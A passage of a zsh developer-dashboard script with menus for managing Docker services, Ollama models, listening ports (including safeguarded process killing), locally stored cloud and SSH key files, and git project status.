        3) clear; echo ""; restart_service "$svc"; _svc_refresh force; echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1; menu_services ;;
        4) # Logs
            clear
            cli_logs "$svc"
            echo "  ${DIM}Press any key...${NC}"; read -rsk1
            menu_service_action "$svc"
            ;;
        5) # Shell — into the configured container with the configured shell
            if [ "$has_shell" = "1" ]; then
                clear; printf "\033[?25h"
                echo "  ${GREEN}Opening ${svc_shell:-sh} in ${svc_container}...${NC}"
                docker exec -it "$svc_container" ${=svc_shell:-sh}
            fi
            menu_services
            ;;
        q) menu_services ;;
    esac
}

# ───────────────────────────────────────────────
#  Menu: Services
# ───────────────────────────────────────────────
menu_services() {
    _menu_loading "⚡ Services"
    # Build dynamic labels/hints from config (one batched status probe)
    _svc_refresh
    local labels="" hints=""
    for i in {1..${#SVC_NAMES[@]}}; do
        local name="${SVC_NAMES[$i]}"
        local st="${_SVC_STATE[$name]:-off}"
        [ -n "$labels" ] && labels+="|"
        [ -n "$hints" ] && hints+="|"
        labels+="${name}"
        hints+="$(dot $st) ${st}"
    done
    labels+="|Start All|Stop All"
    hints+="|${GREEN}Start everything${NC}|${RED}Stop everything${NC}"

    menu "⚡ Services" "$labels" "$hints"

    local total=${#SVC_NAMES[@]}
    if [ "$SELECTED" = "q" ]; then
        menu_main
    elif [ "$SELECTED" = "$((total + 1))" ]; then
        clear; echo ""; start_service all; _svc_refresh force; echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1; menu_services
    elif [ "$SELECTED" = "$((total + 2))" ]; then
        clear; echo ""; stop_service all; _svc_refresh force; echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1; menu_services
    elif [ -n "$SELECTED" ]; then
        menu_service_action "${SVC_NAMES[$SELECTED]}"
    fi
}

# List installed models straight from the on-disk manifests so they show even
# when the ollama server is stopped (`ollama list` needs the running daemon).
_ollama_models_disk() {
    local base="${OLLAMA_MODELS:-$HOME/.ollama/models}/manifests"
    [ -d "$base" ] || return 0
    local m rel tag model ns
    for m in $base/**/*(N.); do
        rel="${m#$base/}"          # <registry>/<namespace>/<model>/<tag>
        tag="${rel:t}"
        model="${${rel:h}:t}"
        ns="${${${rel:h}:h}:t}"
        if [ "$ns" = "library" ]; then
            print -- "${model}:${tag}"
        else
            print -- "${ns}/${model}:${tag}"
        fi
    done | sort -u
}

# ───────────────────────────────────────────────
#  Menu: Ollama Model Management
# ───────────────────────────────────────────────
menu_ollama() {
    _menu_loading "🤖 Ollama Models"
    local ollama_state="off"
    pgrep -x "ollama" >/dev/null 2>&1 && ollama_state="on"

    if [ "$ollama_state" = "off" ]; then
        _spin_stop
        clear; echo ""
        echo "  ${BOLD}${CYAN}Installed Models${NC}  ${DIM}(server stopped)${NC}"
        echo "  ${DIM}─────────────────────────────────────${NC}"
        local disk_out=$(_ollama_models_disk)
        if [ -n "$disk_out" ]; then
            echo "$disk_out" | sed 's/^/  ● /'
        else
            echo "  ${DIM}No models installed${NC}"
        fi
        echo ""
        echo "  ${DIM}Start the server to pull/run/delete:  dev start ollama${NC}"
        echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1
        menu_main
        return
    fi

    # Cached so bouncing between this menu and its sub-screens stays instant;
    # pull/delete clear the ol_ keys below
    _cached ol_count 15 "ollama list | tail -n +2 | wc -l | tr -d ' '"
    local model_count=$REPLY
    _cached ol_running 5 "ollama ps | tail -n +2 | wc -l | tr -d ' '"
    local running_count=$REPLY
    _cached ol_size 300 "du -sh ~/.ollama/models | awk '{print \$1}'"
    local models_size=$REPLY

    local labels="List Models|Running Models|Pull Model|Delete Model|Disk Usage"
    local hints="${CYAN}${model_count}${NC} installed|${CYAN}${running_count}${NC} loaded in memory|${DIM}Download a new model${NC}|${DIM}Remove an installed model${NC}|${DIM}${models_size:-unknown} total${NC}"

    menu "🤖 Ollama Models" "$labels" "$hints"

    case $SELECTED in
        1) # List
            clear; echo ""
            echo "  ${BOLD}${CYAN}Installed Models${NC}"
            echo "  ${DIM}─────────────────────────────────────${NC}"
            ollama list 2>/dev/null | sed 's/^/  /'
            echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1
            menu_ollama
            ;;
        2) # Running
            clear; echo ""
            echo "  ${BOLD}${CYAN}Running Models${NC}"
            echo "  ${DIM}─────────────────────────────────────${NC}"
            local running=$(ollama ps 2>/dev/null | tail -n +2)
            if [ -z "$running" ]; then
                echo "  ${DIM}No models loaded in memory${NC}"
            else
                ollama ps 2>/dev/null | sed 's/^/  /'
            fi
            echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1
            menu_ollama
            ;;
        3) # Pull
            clear; echo ""
            echo "  ${BOLD}Pull a model${NC}"
            echo "  ${DIM}Examples: llama3, mistral, codellama, phi3${NC}"
            echo ""
            echo -n "  ${BOLD}Model name: ${NC}"
            printf "\033[?25h"
            read -r model_name
            printf "\033[?25l"
            if [ -n "$model_name" ]; then
                echo ""
                echo "  ${YELLOW}Pulling ${model_name}...${NC}"
                printf "\033[?25h"
                ollama pull "$model_name" 2>&1 | sed 's/^/  /'
                printf "\033[?25l"
                _cache_clear ol_; _cache_clear mm_ollama
            else
                echo "  ${RED}Cancelled${NC}"
            fi
            echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1
            menu_ollama
            ;;
        4) # Delete
            local -a mlabels=() mhints=() mnames=()
            while IFS= read -r line; do
                [ -z "$line" ] && continue
                local mname=$(echo "$line" | awk '{print $1}')
                local msize=$(echo "$line" | awk '{print $3, $4}')
                mnames+=("$mname")
                mlabels+=("$mname")
                mhints+=("${DIM}${msize}${NC}")
            done < <(ollama list 2>/dev/null | tail -n +2)

            if [ ${#mlabels[@]} -eq 0 ]; then
                clear; echo ""
                echo "  ${DIM}No models installed${NC}"
                echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1
                menu_ollama
                return
            fi

            local joined_l=$(_mjoin "${mlabels[@]}")
            local joined_h=$(_mjoin "${mhints[@]}")

            menu "🗑  Delete Model" "$joined_l" "$joined_h"

            if [ "$SELECTED" != "q" ] && [ -n "$SELECTED" ]; then
                local del_model="${mnames[$SELECTED]}"
                clear; echo ""
                echo "  ${RED}Deleting ${del_model}...${NC}"
                ollama rm "$del_model" 2>&1 | sed 's/^/  /'
                _cache_clear ol_; _cache_clear mm_ollama
                echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1
            fi
            menu_ollama
            ;;
        5) # Disk usage
            clear; echo ""
            echo "  ${BOLD}${CYAN}Ollama Disk Usage${NC}"
            echo "  ${DIM}─────────────────────────────────────${NC}"
            echo "  ${BOLD}Total:${NC} ${models_size:-unknown}"
            echo ""
            echo "  ${BOLD}Per model:${NC}"
            ollama list 2>/dev/null | tail -n +2 | awk '{printf "  %-30s %s %s\n", $1, $3, $4}' | sed 's/^/  /'
            echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1
            menu_ollama
            ;;
        q) menu_main ;;
    esac
}

# ───────────────────────────────────────────────
#  Smart Port Management
# ───────────────────────────────────────────────
# Resolve the project root directory that owns a PID — the git repo enclosing the
# process's actual WORKING DIRECTORY. Using `-d cwd` (the cwd descriptor only)
# instead of scanning every open file means we never mislabel a port with an
# unrelated project a file just happens to be open in. Prints nothing when the
# cwd isn't inside a git repo, so callers fall back to the honest process name
# rather than guessing.
_pid_to_project() {
    local pid="$1"
    local cwd
    cwd=$(lsof -a -d cwd -p "$pid" -Fn 2>/dev/null | sed -n 's/^n//p' | head -1)
    local check="$cwd"
    while [ -n "$check" ] && [ "$check" != "/" ]; do
        [ -d "$check/.git" ] && { echo "$check"; return; }
        check=$(dirname "$check")
    done
    echo ""
}

# Map a bare port number to a configured service name (single source of truth,
# driven by SVC_NAMES/SVC_PORTS) — replaces the port numbers hardcoded in five
# places, which drifted whenever a service port was changed in config.
_port_service_name() {
    local want="$1" i
    [ -n "$want" ] || { echo ""; return; }   # empty must never match an empty SVC_PORTS field
    for i in {1..${#SVC_NAMES[@]}}; do
        [ -n "${SVC_PORTS[$i]}" ] && [ "${SVC_PORTS[$i]}" = "$want" ] && { echo "${SVC_NAMES[$i]}"; return; }
    done
    echo ""
}

# Resolve what project/service is actually using a port
_port_identity() {
    local port="$1"
    local proc="$2"
    local pid="$3"

    local port_num="${port##*:}"

    # Configured service on this port (from config, not hardcoded)
    local svc=$(_port_service_name "$port_num")
    [ -n "$svc" ] && { echo "$svc"; return; }

    # Prefer the LIVE owner (trace the blocking PID's cwd) over the static
    # registry — a stale registration on a reused port would mislabel it.
    local proj_dir=$(_pid_to_project "$pid")
    if [ -n "$proj_dir" ]; then
        basename "$proj_dir"
        return
    fi

    # Fall back to the registry (guard against a corrupt file)
    local registered=$(python3 - "$PORT_REGISTRY" "$port_num" <<'PYEOF'
import json, sys
try:
    with open(sys.argv[1]) as f: d = json.load(f)
except Exception:
    sys.exit(0)
p = int(sys.argv[2])
for name, info in d.items():
    if info.get('port') == p:
        print(name); break
PYEOF
)
    [ -n "$registered" ] && echo "$registered" && return

    echo "$proc"
}

# Shared atomic read-modify-write of the port registry. A flock serializes
# concurrent writers (TUI + MCP), json.load failures fall back to {} instead of
# crashing, and os.replace() makes the swap atomic so a reader never sees a
# truncated file. Extra argv are op-specific and consumed by the mutate() body.
_port_registry_mutate() {
    local op="$1"; shift
    python3 - "$PORT_REGISTRY" "$op" "$@" <<'PYEOF'
import json, sys, os, tempfile
try:
    import fcntl
except ImportError:
    fcntl = None

reg, op = sys.argv[1], sys.argv[2]
args = sys.argv[3:]
lockf = None
try:
    if fcntl:
        lockf = open(reg + ".lock", "w")
        fcntl.flock(lockf, fcntl.LOCK_EX)
    try:
        with open(reg) as f:
            data = json.load(f)
        if not isinstance(data, dict):
            data = {}
    except Exception:
        data = {}   # missing or corrupt → start clean

    if op == "register":
        name, port, d, dt = args[0], int(args[1]), args[2], args[3]
        data[name] = {"port": port, "dir": d, "registered": dt}
    elif op == "unregister":
        data.pop(args[0], None)

    dirn = os.path.dirname(os.path.abspath(reg)) or "."
    fd, tmp = tempfile.mkstemp(dir=dirn, prefix=".dev_ports.")
    try:
        with os.fdopen(fd, "w") as f:
            json.dump(data, f, indent=2)
        os.replace(tmp, reg)
    except Exception:
        try: os.unlink(tmp)
        except OSError: pass
        raise
finally:
    if lockf: lockf.close()
PYEOF
}

# Register a project's port
_port_register() {
    local name="$1" port="$2" dir="$3"
    _port_registry_mutate register "$name" "$port" "$dir" "$(date +%Y-%m-%d)"
}

# Unregister a project
_port_unregister() {
    local name="$1"
    _port_registry_mutate unregister "$name"
}

# Check if a port is available
_port_available() {
    local port="$1"
    lsof -iTCP:"$port" -sTCP:LISTEN -nP &>/dev/null && return 1 || return 0
}

# Find next available port starting from a base
_port_next_free() {
    local base="$1"
    local port=$base
    while ! _port_available "$port"; do
        port=$((port + 1))
        [ "$port" -gt $((base + 100)) ] && echo "" && return
    done
    echo "$port"
}

# CLI: show smart port map
cli_ports() {
    echo ""
    echo "  ${BOLD}${CYAN}Port Map${NC}  ${DIM}$(date '+%H:%M:%S')${NC}"
    echo "  ${DIM}─────────────────────────────────────────────────────────${NC}"
    echo ""

    # Gather all listening ports in one lsof call
    local port_lines=$(lsof -iTCP -sTCP:LISTEN -nP 2>/dev/null | awk 'NR>1' | grep -iE "node|python|mongod|ollama|com\.docke|docker|Electron|ruby|java|deno" | sort -t: -k2 -n)

    if [ -z "$port_lines" ]; then
        echo "  ${DIM}No active ports${NC}"
        echo ""
        return
    fi

    # Collect unique PIDs to batch-resolve project dirs
    local -A pid_project
    local pids=$(echo "$port_lines" | awk '{print $2}' | sort -u)

    # Batch: get each PID's WORKING DIRECTORY (only) in ONE lsof call, and map
    # PID → the enclosing git project PATH. Using the cwd descriptor (not every
    # open file) is what keeps the label correct.
    local all_pids_csv=$(echo "$pids" | tr '\n' ',' | sed 's/,$//')
    local cwd_data=$(lsof -a -d cwd -p "$all_pids_csv" -Fpn 2>/dev/null)

    local cur_pid=""
    while IFS= read -r fline; do
        case "$fline" in
            p*) cur_pid="${fline#p}" ;;
            n*)
                local check="${fline#n}"
                while [ -n "$check" ] && [ "$check" != "/" ]; do
                    if [ -d "$check/.git" ]; then
                        pid_project[$cur_pid]="$check"   # full project path
                        break
                    fi
                    check=$(dirname "$check")
                done
                ;;
        esac
    done <<< "$cwd_data"

    # Load registry for fallback
    local -A reg_names
    if [ -f "$PORT_REGISTRY" ]; then
        while IFS='|' read -r rn rp; do
            [ -n "$rn" ] && reg_names[$rp]="$rn"
        done < <(python3 -c "
import json
with open('$PORT_REGISTRY') as f: d=json.load(f)
for n,i in d.items(): print(f\"{n}|{i.get('port','')}\")
" 2>/dev/null)
    fi

    # Render
    while IFS= read -r line; do
        [ -z "$line" ] && continue
        local proc=$(echo "$line" | awk '{print $1}')
        local pid=$(echo "$line" | awk '{print $2}')
        local port_raw=$(echo "$line" | awk '{print $9}')
        local port_num=$(echo "$port_raw" | grep -oE '[0-9]+$')

        # Resolve identity, most-trustworthy signal first:
        #   1. a configured service on this port (from config)
        #   2. the git project enclosing the owning PID's working directory
        #   3. the port registry (only if the live PID told us nothing)
        #   4. the raw process name — honest "don't know the folder" fallback
        local identity="" folder="" icon="${CYAN}●${NC}"
        local svc=$(_port_service_name "$port_num")
        if [ -n "$svc" ]; then
            identity="$svc"; icon="${GREEN}●${NC}"           # service
        elif [ -n "${pid_project[$pid]}" ]; then
            local ppath="${pid_project[$pid]}"
            identity=$(basename "$ppath")                    # project folder name
            folder="${ppath/#$HOME/~}"                       # its path, ~ for $HOME
        elif [ -n "${reg_names[$port_num]}" ]; then
            identity="${reg_names[$port_num]}"               # registered name
        else
            identity="$proc"                                 # unknown → process only
        fi

        printf "  ${icon}  ${BOLD}%-20s${NC} ${CYAN}:%-6s${NC} ${DIM}PID:%-8s %s${NC}" "$identity" "$port_num" "$pid" "$proc"
        [ -n "$folder" ] && printf "  ${DIM}%s${NC}" "$folder"
        printf "\n"
    done <<< "$port_lines"

    # Registered but not running
    if [ -f "$PORT_REGISTRY" ]; then
        local has_inactive=0
        while IFS='|' read -r rname rport _; do
            [ -z "$rname" ] && continue
            if _port_available "$rport" 2>/dev/null; then
                [ "$has_inactive" -eq 0 ] && echo "" && echo "  ${BOLD}Registered (not running):${NC}" && has_inactive=1
                echo "  ${DIM}○  ${rname}  :${rport}${NC}"
            fi
        done < <(python3 -c "
import json
with open('$PORT_REGISTRY') as f: d=json.load(f)
for n,i in d.items(): print(f\"{n}|{i.get('port','')}|{i.get('dir','')}\")
" 2>/dev/null)
    fi

    echo ""
}

# CLI: port commands
cli_port() {
    local subcmd="$1"
    case $subcmd in
        check)
            local port="$2"
            if [ -z "$port" ]; then
                echo ""; echo "  ${RED}Usage:${NC} dev port check <port>"; echo ""; return
            fi
            # lsof rejects a bad port spec, which used to read as "available"
            if [[ "$port" != <1-65535> ]]; then
                echo ""; echo "  ${RED}✗${NC} Port must be a number 1-65535 (got '${port}')"; echo ""; return 1
            fi
            if _port_available "$port"; then
                echo ""; echo "  ${GREEN}✓${NC} Port ${port} is available"; echo ""
            else
                local pid=$(lsof -iTCP:"$port" -sTCP:LISTEN -nP 2>/dev/null | awk 'NR==2 {print $2}')
                local proc=$(lsof -iTCP:"$port" -sTCP:LISTEN -nP 2>/dev/null | awk 'NR==2 {print $1}')
                local identity=$(_port_identity "*:$port" "$proc" "$pid")
                echo ""; echo "  ${RED}✗${NC} Port ${port} is in use by ${BOLD}${identity}${NC} ${DIM}(PID: ${pid})${NC}"
                local next=$(_port_next_free "$port")
                [ -n "$next" ] && echo "  ${GREEN}→${NC} Next available: ${next}"
                echo ""
            fi
            ;;
        register)
            local name="$2" port="$3" dir="$4"
            if [ -z "$name" ] || [ -z "$port" ]; then
                echo ""; echo "  ${RED}Usage:${NC} dev port register <name> <port> [dir]"; echo ""; return
            fi
            if [[ "$port" != <-> ]]; then
                echo ""; echo "  ${RED}✗${NC} Port must be numeric (got '${port}')"; echo ""; return 1
            fi
            if _port_register "$name" "$port" "${dir:-$(pwd)}"; then
                echo ""; echo "  ${GREEN}✓${NC} Registered ${name} on port ${port}"; echo ""
            else
                echo ""; echo "  ${RED}✗${NC} Failed to update port registry"; echo ""; return 1
            fi
            ;;
        unregister)
            local name="$2"
            if [ -z "$name" ]; then
                echo ""; echo "  ${RED}Usage:${NC} dev port unregister <name>"; echo ""; return
            fi
            if _port_unregister "$name"; then
                echo ""; echo "  ${GREEN}✓${NC} Unregistered ${name}"; echo ""
            else
                echo ""; echo "  ${RED}✗${NC} Failed to update port registry"; echo ""; return 1
            fi
            ;;
        free)
            local base="${2:-3000}"
            if [[ "$base" != <1-65535> ]]; then
                echo ""; echo "  ${RED}✗${NC} Port must be a number 1-65535 (got '${base}')"; echo ""; return 1
            fi
            local next=$(_port_next_free "$base")
            echo ""; echo "  ${GREEN}✓${NC} Next free port from ${base}: ${BOLD}${next}${NC}"; echo ""
            ;;
        map|"")
            cli_ports
            ;;
        *)
            echo ""
            echo "  ${RED}Unknown:${NC} $subcmd"
            echo "  ${DIM}Commands: dev port [map|check|free|register|unregister]${NC}"
            echo ""
            ;;
    esac
}

# Enhanced TUI ports menu
menu_ports() {
    _menu_loading "🔌 Ports"
    local -a plabels=() phints=() ppids=() pports=() pprocs=()

    # Single lsof call for ports
    local port_lines=$(lsof -iTCP -sTCP:LISTEN -nP 2>/dev/null | awk 'NR>1' | grep -iE "node|python|mongod|ollama|com\.docke|docker|Electron|ruby|java|deno" | sort -t: -k2 -n)

    # Batch PID → project resolution
    local -A pid_project
    if [ -n "$port_lines" ]; then
        local pids=$(echo "$port_lines" | awk '{print $2}' | sort -u)
        local all_pids_csv=$(echo "$pids" | tr '\n' ',' | sed 's/,$//')
        # cwd descriptor only → the enclosing git project PATH (accurate label).
        local cwd_data=$(lsof -a -d cwd -p "$all_pids_csv" -Fpn 2>/dev/null)
        local cur_pid=""
        while IFS= read -r fline; do
            case "$fline" in
                p*) cur_pid="${fline#p}" ;;
                n*) local check="${fline#n}"
                    while [ -n "$check" ] && [ "$check" != "/" ]; do
                        [ -d "$check/.git" ] && { pid_project[$cur_pid]="$check"; break; }
                        check=$(dirname "$check")
                    done ;;
            esac
        done <<< "$cwd_data"
    fi

    while IFS= read -r line; do
        [ -z "$line" ] && continue
        local proc=$(echo "$line" | awk '{print $1}')
        local pid=$(echo "$line" | awk '{print $2}')
        local port_raw=$(echo "$line" | awk '{print $9}')
        local port_num=$(echo "$port_raw" | grep -oE '[0-9]+$')

        # Service on this port, else the owning PID's project folder, else the
        # raw process name — never a guessed folder.
        local identity=$(_port_service_name "$port_num")
        local folder=""
        if [ -z "$identity" ]; then
            if [ -n "${pid_project[$pid]}" ]; then
                identity=$(basename "${pid_project[$pid]}")
                folder="${pid_project[$pid]/#$HOME/~}"
            else
                identity="$proc"
            fi
        fi

        # Docker publishes every container port through com.docker.backend, so
        # the listening PID is the Docker VM, not the container — killing it
        # tears down ALL containers. Flag these so the kill path routes to
        # `docker stop` instead of `kill -9`.
        local dock=0
        [[ "$proc" == com.docke* ]] && dock=1

        plabels+=("${identity}")
        local dhint=""
        [ "$dock" -eq 1 ] && dhint="  ${YELLOW}[docker]${NC}"
        [ -n "$folder" ] && dhint="${dhint}  ${DIM}${folder}${NC}"
        phints+=("${CYAN}:${port_num}${NC}  ${DIM}PID:${pid}  ${proc}${NC}${dhint}")
        ppids+=("${pid}")
        pports+=("${port_num}")
        pprocs+=("${proc}")
    done <<< "$port_lines"

    if [ ${#plabels[@]} -eq 0 ]; then
        menu "🔌 Ports" "No active ports" "${YELLOW}Nothing listening${NC}"
        menu_main
        return
    fi

    local joined_l=$(_mjoin "${plabels[@]}")
    local joined_h=$(_mjoin "${phints[@]}")

    menu "🔌 Ports  ${DIM}(${#plabels[@]} active — enter to kill)${NC}" "$joined_l" "$joined_h"

    if [ "$SELECTED" != "q" ] && [ -n "$SELECTED" ]; then
        local kill_pid="${ppids[$SELECTED]}"
        local kill_name="${plabels[$SELECTED]}"
        local kill_port="${pports[$SELECTED]}"
        local kill_proc="${pprocs[$SELECTED]}"
        clear; echo ""; printf "\033[?25h"

        if [[ "$kill_proc" == com.docke* ]]; then
            # Never SIGKILL the Docker backend — that kills every container.
            # Resolve the container publishing this port and stop just that one.
            local container=$(docker ps --format '{{.Names}} {{.Ports}}' 2>/dev/null \
                | awk -v p=":${kill_port}->" 'index($0,p){print $1; exit}')
            if [ -n "$container" ]; then
                echo "  ${YELLOW}:${kill_port} is published by Docker container ${BOLD}${container}${NC}"
                printf "  Stop container ${BOLD}%s${NC}? [y/N] " "$container"
                local ans; read -rk1 ans; echo ""
                if [[ "$ans" == [yY] ]]; then
                    if _bounded_out 15 docker stop "$container"; then
                        echo "  ${GREEN}Stopped container ${container}${NC}"
                    else
                        echo "  ${RED}Failed to stop ${container} (daemon wedged?)${NC}"
                    fi
                else
                    echo "  ${DIM}Cancelled${NC}"
                fi
            else
                echo "  ${YELLOW}:${kill_port} is served by the Docker backend (PID ${kill_pid}).${NC}"
                echo "  ${DIM}Refusing to kill it — that would stop ALL containers."
                echo "  Use the Services menu or 'dev stop <service>' instead.${NC}"
            fi
            sleep 1.2
            _svc_refresh force; _cache_clear mm_ports
            menu_ports
            return
        fi

        # Re-verify the PID still owns this port — the menu may have sat open for
        # a while and the PID could have exited (and been reused by something else).
        local live_pid=$(lsof -tiTCP:"${kill_port}" -sTCP:LISTEN -nP 2>/dev/null | head -1)
        if [ "$live_pid" != "$kill_pid" ]; then
            echo "  ${YELLOW}Port :${kill_port} state changed — PID ${kill_pid} no longer owns it. Not killing.${NC}"
            sleep 1.2
            _cache_clear mm_ports; menu_ports; return
        fi

        # Graceful first, then escalate.
        kill -TERM "$kill_pid" 2>/dev/null
        local waited=0
        while [ $waited -lt 6 ] && kill -0 "$kill_pid" 2>/dev/null; do sleep 0.25; waited=$((waited+1)); done
        if kill -0 "$kill_pid" 2>/dev/null; then
            kill -9 "$kill_pid" 2>/dev/null
        fi

        if kill -0 "$kill_pid" 2>/dev/null; then
            echo "  ${RED}Failed to kill ${kill_name} (PID ${kill_pid}) — permission denied?${NC}"
        else
            echo "  ${GREEN}Killed ${kill_name} on :${kill_port} (PID: ${kill_pid})${NC}"
        fi
        sleep 1
        _svc_refresh force; _cache_clear mm_ports
        menu_ports
    else
        menu_main
    fi
}

# ───────────────────────────────────────────────
#  Menu: Cloud
# ───────────────────────────────────────────────
menu_cloud() {
    _menu_loading "☁️  Cloud"
    # Count via glob-to-array with the (N) qualifier: an empty/missing dir
    # yields an empty array → 0. (A bare `ls <glob> | wc -l` is broken here:
    # with NULL_GLOB a non-matching glob vanishes and `ls` lists the CWD,
    # which is why empty Azure/GCP dirs reported the home folder's file count.)
    local aws_files=($DEV_CLOUD/aws_pem_keys/*.pem(N)); local aws_n=${#aws_files}
    local az_files=($DEV_CLOUD/azure_pem_keys/*.pem(N)); local az_n=${#az_files}
    local gcp_files=($DEV_CLOUD/gcp_keys/*(N)); local gcp_n=${#gcp_files}
    # Network call — cache it so back/forward navigation doesn't stall
    _cached cloud_vercel 3600 "vercel whoami"
    local vercel_u="${REPLY:-not logged in}"
    local ssh_files=(~/.ssh/*.pub(N)); local ssh_n=${#ssh_files}

    local labels="AWS|Azure|GCP|Vercel|SSH Keys"
    local hints="${CYAN}${aws_n}${NC} PEM keys|${CYAN}${az_n}${NC} PEM keys|${CYAN}${gcp_n}${NC} keys|${GREEN}${vercel_u}${NC}|${CYAN}${ssh_n}${NC} keys"

    menu "☁️  Cloud" "$labels" "$hints"

    case $SELECTED in
        1) menu_cloud_aws ;;
        2) menu_cloud_folder "Azure PEM Keys" $DEV_CLOUD/azure_pem_keys "*.pem" menu_cloud ;;
        3) menu_cloud_folder "GCP Keys" $DEV_CLOUD/gcp_keys "*" menu_cloud ;;
        4) clear; echo ""; echo "  ${BOLD}Vercel${NC}"; echo "  User: ${GREEN}${vercel_u}${NC}"; echo ""; vercel project list 2>/dev/null | head -15; echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1; menu_cloud ;;
        5) menu_cloud_folder "SSH Keys" ~/.ssh "*.pub" menu_cloud ;;
        q) menu_main ;;
    esac
}

menu_cloud_aws() {
    _menu_loading "☁️  AWS"
    # Network call (AWS STS) — cache it so re-entering this menu is instant
    _cached cloud_aws_id 3600 'aws sts get-caller-identity --query "Account" --output text'
    local aws_id=$REPLY
    local status_hint=""
    [ -n "$aws_id" ] && [ "$aws_id" != "None" ] && status_hint="${GREEN}Logged in (${aws_id})${NC}" || status_hint="${RED}Not logged in${NC}"

    local aws_files=($DEV_CLOUD/aws_pem_keys/*.pem(N))
    local labels="PEM Keys|Login Status"
    local hints="${#aws_files} keys in $DEV_CLOUD/aws_pem_keys/|${status_hint}"

    menu "☁️  AWS" "$labels" "$hints"

    case $SELECTED in
        1) menu_cloud_folder "AWS PEM Keys" $DEV_CLOUD/aws_pem_keys "*.pem" menu_cloud_aws ;;
        2) clear; echo ""; echo "  ${BOLD}AWS Status${NC}"; echo "  ${status_hint}"; echo "  Region: $(aws configure get region 2>/dev/null || echo 'not set')"; echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1; menu_cloud_aws ;;
        q) menu_cloud ;;
    esac
}

menu_cloud_folder() {
    local title="$1" dir="$2" pattern="$3"
    # Where back goes — folders opened from the AWS menu return there
    local back="${4:-menu_cloud}"

    local -a flabels=() fhints=()
    for f in ${dir}/${~pattern}; do
        [ ! -e "$f" ] && continue
        local name=$(basename "$f")
        local size=$(ls -lh "$f" 2>/dev/null | awk '{print $5}')
        flabels+=("$name")
        fhints+=("${DIM}${size}  ${f}${NC}")
    done

    if [ ${#flabels[@]} -eq 0 ]; then
        menu "📁 ${title}" "Empty" "${YELLOW}No keys found in ${dir}${NC}"
        $back
        return
    fi

    local joined_l=$(_mjoin "${flabels[@]}")
    local joined_h=$(_mjoin "${fhints[@]}")

    menu "📁 ${title}" "$joined_l" "$joined_h"

    if [ "$SELECTED" != "q" ] && [ -n "$SELECTED" ]; then
        local file="${dir}/${flabels[$SELECTED]}"
        clear
        echo ""
        echo "  ${BOLD}${flabels[$SELECTED]}${NC}"
        echo "  ${DIM}─────────────────────────────────────${NC}"
        echo "  Path: ${CYAN}${file}${NC}"
        echo "  Size: $(ls -lh "$file" | awk '{print $5}')"
        echo ""
        echo "  ${BOLD}SSH command:${NC}"
        if [[ "$file" == *.pub ]]; then
            # A .pub is the public key — `ssh -i` wants the PRIVATE key.
            echo "  ${GREEN}ssh -i ${file%.pub} user@host${NC}"
            echo "  ${DIM}(add to a server: ssh-copy-id -i ${file} user@host)${NC}"
        else
            echo "  ${GREEN}ssh -i ${file} user@host${NC}"
        fi
        echo ""
        echo "  ${DIM}Press any key...${NC}"
        read -rsk1
        menu_cloud_folder "$title" "$dir" "$pattern" "$back"
    else
        $back
    fi
}

# ───────────────────────────────────────────────
#  Menu: Projects
# ───────────────────────────────────────────────
# Build git status hint for a repo dir
repo_hint() {
    local dir="$1"
    if [ -d "$dir/.git" ]; then
        local branch=$(git -C "$dir" branch --show-current 2>/dev/null)
        local staged=$(git -C "$dir" diff --cached --numstat 2>/dev/null | wc -l | tr -d ' ')
        local unstaged=$(git -C "$dir" diff --numstat 2>/dev/null | wc -l | tr -d ' ')
        local untracked=$(git -C "$dir" ls-files --others --exclude-standard 2>/dev/null | wc -l | tr -d ' ')
        local ahead=$(git -C "$dir" rev-list --count @{u}..HEAD 2>/dev/null || echo "0")

        local status_parts="${CYAN}${branch}${NC}"
        [ "$staged" -gt 0 ] && status_parts+="  ${GREEN}+${staged} staged${NC}"
        [ "$unstaged" -gt 0 ] && status_parts+="  ${YELLOW}~${unstaged} modified${NC}"
        [ "$untracked" -gt 0 ] && status_parts+="  ${RED}?${untracked} untracked${NC}"
        [ "$ahead" -gt 0 ] 2>/dev/null && status_parts+="  ${BLUE}↑${ahead} to push${NC}"
        [ "$staged" -eq 0 ] && [ "$unstaged" -eq 0 ] && [ "$untracked" -eq 0 ] && status_parts+="  ${GREEN}● clean${NC}"

        local has_readme=0
        for rf in README.md readme.md README README.txt; do
            [ -f "$dir/$rf" ] && has_readme=1 && break
        done
        [ "$has_readme" -eq 1 ] && status_parts+="  ${DIM}📄${NC}" || status_parts+="  ${DIM}no readme${NC}"
        echo "$status_parts"
    else
        echo "${RED}no git${NC}"
    fi
}

# Where "back" from menu_project_action goes (set by the listing menus)
_PROJ_BACK=""
_PROJ_BACK_NAME=""
_PROJ_BACK_DIR=""

menu_projects() {
    _menu_loading "📂 Projects"
    _PROJ_BACK="" _PROJ_BACK_NAME="" _PROJ_BACK_DIR=""
    _tok_load
    local -a clabels=() chints=() cdirs=()
    local other_count=0

    # Add Recent projects if file exists and has entries
    if [ -f "$DEV_RECENT" ] && [ -s "$DEV_RECENT" ]; then
        local recent_n=$(wc -l < "$DEV_RECENT" | tr -d ' ')
        cdirs+=("__recent__")
        clabels+=("⏱ Recent")
        chints+=("${CYAN}${recent_n}${NC} recently opened")
    fi

    # Find categories (dirs that are not git repos themselves, or are but also contain sub-repos)
    for dir in $DEV_PROJECTS/*/; do
        [ ! -d "$dir" ] && continue
        local name=$(basename "$dir")

        if [ ! -d "$dir/.git" ]; then
            # Pure category folder (no .git) — always a category
            _cached "catn:$dir" 60 "find ${(q)dir} -name '.git' -type d -maxdepth 3 | wc -l | tr -d ' '"
            local repo_count=$REPLY
            cdirs+=("$dir")
            clabels+=("${name}/")
            _tok_badge "$dir"
            if [ "$repo_count" -eq 0 ]; then
                chints+=("${DIM}empty${NC}$REPLY")
            else
                chints+=("${CYAN}${repo_count}${NC} repos$REPLY")
            fi
        elif [ -d "$dir/.git" ]; then
            # Has .git — check if it also contains sub-repos
